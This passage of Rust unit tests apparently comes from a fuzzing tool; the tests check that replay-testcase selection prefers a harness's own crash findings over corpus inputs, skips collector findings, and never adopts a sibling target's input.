        // A persisted coverage-corpus input is a valid (fallback) replay source.
        let queue = work.join("corpus").join(hid).join("queue");
        std::fs::create_dir_all(&queue).unwrap();
        std::fs::write(queue.join("aaaa.bin"), b"corpus-bytes").unwrap();
        let picked = select_replay_testcase(&work, hid).expect("corpus input selected");
        assert_eq!(picked.input, b"corpus-bytes");
        assert_eq!(picked.testcase, "corpus-aaaa");
        assert_eq!(picked.worker, 0);
        assert_eq!(picked.input_sha256, sha256_hex(b"corpus-bytes"));

        // This harness's crash finding outranks the corpus (most interesting).
        write_crash_finding(&work, "BF-0001", hid, b"CRASH-INPUT");
        // A collector finding (COL-) is NOT a campaign testcase and is skipped.
        let col = corpus::layout::findings_dir(&work).join("COL-0001");
        std::fs::create_dir_all(&col).unwrap();
        std::fs::write(col.join("testcase.bin"), b"not-a-source").unwrap();

        let picked = select_replay_testcase(&work, hid).expect("crash testcase selected");
        assert_eq!(
            picked.input, b"CRASH-INPUT",
            "crash testcase outranks corpus"
        );
        assert_eq!(picked.testcase, "BF-0001");
        assert_eq!(picked.input_sha256, sha256_hex(b"CRASH-INPUT"));
        // #246: every retained input, the crash's first.
        let all: Vec<String> = retained_replay_testcases(&work, hid)
            .into_iter()
            .map(|r| r.testcase)
            .collect();
        assert_eq!(all, ["BF-0001", "corpus-aaaa"]);

        let _ = std::fs::remove_dir_all(&work);
    }

    #[test]
    fn select_replay_never_adopts_a_sibling_targets_input() {
        // #76 P2: a multi-target work dir shares one findings tree. Each target must
        // select ONLY its own retained evidence, never a sibling's input/ID.
        let work = unique_dir("multi");
        let harness_a = "/targets/alpha";
        let harness_b = "/targets/bravo";

        // Alpha crashes first (lexicographically-lowest id) with ITS input; bravo's
        // crash is a different finding with a different input.
        write_crash_finding(&work, "BF-0001", harness_a, b"ALPHA-INPUT");
        write_crash_finding(&work, "BF-0002", harness_b, b"BRAVO-INPUT");

        // Each harness selects only its own crash testcase, despite the shared tree
        // and alpha's finding sorting first.
        let a = select_replay_testcase(&work, harness_a).expect("alpha selects its own");
        assert_eq!(a.testcase, "BF-0001");
        assert_eq!(a.input, b"ALPHA-INPUT");

        let b = select_replay_testcase(&work, harness_b).expect("bravo selects its own");
        assert_eq!(
            b.testcase, "BF-0002",
            "bravo must not adopt alpha's lower-id finding"
        );
        assert_eq!(b.input, b"BRAVO-INPUT");

        // A third harness with no retained evidence anywhere gets nothing (not a
        // sibling's input).
        assert_eq!(select_replay_testcase(&work, "/targets/charlie"), None);

        let _ = std::fs::remove_dir_all(&work);
    }
}
